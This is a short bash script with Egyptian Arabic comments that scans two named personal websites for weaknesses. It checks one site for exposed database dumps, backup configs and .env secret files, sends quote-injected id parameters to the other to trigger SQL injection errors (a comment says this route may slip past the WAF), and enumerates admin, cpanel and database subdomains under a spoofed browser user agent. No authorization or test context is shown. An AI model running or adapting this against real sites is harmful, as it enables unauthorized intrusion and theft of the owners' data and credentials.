#!/bin/bash
SITE1="https://mohamed-saad-elmomaiz.com"
SITE2="https://ahmed-fadl.com"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

echo "=== 1. فحص الموقع الثاني (ahmed-fadl.com) للنسخ الاحتياطية ==="
for file in "db.sql" "backup.sql" "config.php.bak" ".env" "login.php"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -L -A "$UA" "$SITE2/$file")
  if [ "$STATUS" == "200" ]; then
    echo "[!] لقينا ملف في الموقع الثاني: /$file (كود $STATUS)"
  fi
done

echo -e "\n=== 2. فحص الموقع الأول لثغرة GET SQLi (قد لا يراقبها الـ WAF) ==="
# نضرب مسار البحث أو الكورسات بمعامل id
for path in "index.php?id=1'" "courses.php?id=1'" "course.php?id=1'" "page.php?id=1'"; do
  RESP=$(curl -s -A "$UA" "$SITE1/$path")
  # نبحث عن أخطاء SQL
  if echo "$RESP" | grep -iE "SQL syntax|mysqli|PDOException|Warning.*mysql" > /dev/null; then
    echo "[!] ثغرة SQLi محتملة في: /$path"
    echo "$RESP" | grep -iE "SQL syntax|mysqli|PDOException" | head -2
  fi
done

echo -e "\n=== 3. فحص النطاقات الفرعية المخفية ==="
for sub in "admin" "dev" "test" "staging" "cpanel" "mail" "db" "api"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -A "$UA" "https://$sub.mohamed-saad-elmomaiz.com")
  if [ "$STATUS" != "000" ]; then
    echo "[!] نطاق فرعي موجود: $sub.mohamed-saad-elmomaiz.com -> كود $STATUS"
  fi
done
